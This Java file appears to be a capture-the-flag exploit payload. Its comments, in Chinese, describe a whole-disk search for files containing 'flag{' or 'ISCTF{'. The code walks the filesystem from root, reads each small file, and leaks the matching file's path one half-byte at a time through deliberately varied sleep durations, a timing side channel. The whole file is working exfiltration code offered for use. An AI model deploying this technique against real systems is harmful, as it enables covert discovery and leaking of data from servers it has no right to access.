import java.nio.file.*;
import java.nio.file.attribute.BasicFileAttributes;

// 全盘找出含 flag{ 或 ISCTF{ 的文件，把【文件路径】按 ASCII 半字节编码回传
// 和 Scan.java 读取逻辑一样：偶数 IDX 取低4位，奇数取高4位，两发一个字符
public class FindPath {
    static final int IDX = 0;

    public static void open() {
        final String[] path = { null };
        try {
            Files.walkFileTree(Paths.get("/"), new SimpleFileVisitor<Path>() {
                @Override
                public FileVisitResult preVisitDirectory(Path d, BasicFileAttributes a) {
                    String s = d.toString();
                    if (s.startsWith("/proc") || s.startsWith("/sys") || s.startsWith("/dev"))
                        return FileVisitResult.SKIP_SUBTREE;
                    return FileVisitResult.CONTINUE;
                }
                @Override
                public FileVisitResult visitFile(Path p, BasicFileAttributes a) {
                    if (a.size() > 500000) return FileVisitResult.CONTINUE;
                    try {
                        String c = new String(Files.readAllBytes(p), "UTF-8");
                        if (c.contains("ISCTF{") || c.toLowerCase().contains("flag{")) {
                            path[0] = p.toAbsolutePath().toString();
                            return FileVisitResult.TERMINATE;
                        }
                    } catch (Throwable t) {}
                    return FileVisitResult.CONTINUE;
                }
            });
        } catch (Throwable t) {}

        try {
            if (path[0] == null || IDX / 2 >= path[0].length()) {
                Thread.sleep(9000L); return;   // 没找到 / 读完 哨兵
            }
            int ch = path[0].charAt(IDX / 2);
            int nib = (IDX % 2 == 0) ? (ch & 15) : ((ch >> 4) & 15);
            Thread.sleep(3000L + 300L * nib);
        } catch (Throwable t) {}
    }
}
